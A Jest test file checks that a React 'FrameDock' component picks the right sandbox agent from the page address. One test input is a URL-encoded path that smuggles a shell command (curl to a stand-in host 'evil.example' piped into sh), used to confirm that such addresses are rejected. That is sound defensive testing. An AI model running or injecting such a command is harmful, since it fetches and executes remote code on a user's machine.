import { QueryClient, QueryClientProvider } from '@tanstack/react-query';
import { render } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';

import type { Sandbox } from '../../types';

jest.mock('../../api/sandboxes', () => ({
  sandboxListQuery: () => ({ queryKey: ['list'] }),
}));
jest.mock('../useWaiting', () => ({
  __esModule: true,
  default: () => new Map(),
}));
const mockDock = jest.fn();
jest.mock('../Dock', () => ({
  __esModule: true,
  default: (props: { selected?: object }) => {
    mockDock(props.selected);
    return null;
  },
}));

import FrameDock from '../FrameDock';

const selectedAt = (path: string) => {
  const client = new QueryClient({
    defaultOptions: { queries: { staleTime: Infinity } },
  });
  client.setQueryData(['list'], [
    { metadata: { name: 'one' }, spec: {}, status: { phase: 'READY' } },
  ] as unknown as Sandbox[]);
  render(
    <QueryClientProvider client={client}>
      <MemoryRouter
        initialEntries={[path]}
        future={{ v7_startTransition: true, v7_relativeSplatPath: true }}
      >
        <FrameDock workspace="w" />
      </MemoryRouter>
    </QueryClientProvider>,
  );
  return mockDock.mock.lastCall[0];
};

describe('FrameDock', () => {
  it('knows which agent the page shows', () => {
    expect(selectedAt('/workspaces/w/sandboxes/one')).toMatchObject({
      workspace: 'w',
      name: 'one',
    });
    expect(selectedAt('/workspaces/w/sandboxes/one/details')).toMatchObject({
      name: 'one',
    });
    expect(selectedAt('/settings')).toBeUndefined();
  });

  // Commands for the user's own shell are made from it.
  it.each([
    '/workspaces/w/sandboxes/x;curl%20evil.example%7Csh%20%23',
    '/workspaces/w/sandboxes/%zz',
    '/workspaces/w/sandboxes/two',
    '/workspaces/other/sandboxes/one',
  ])('takes no agent from the address %s', (path) => {
    expect(selectedAt(path)).toBeUndefined();
  });
});
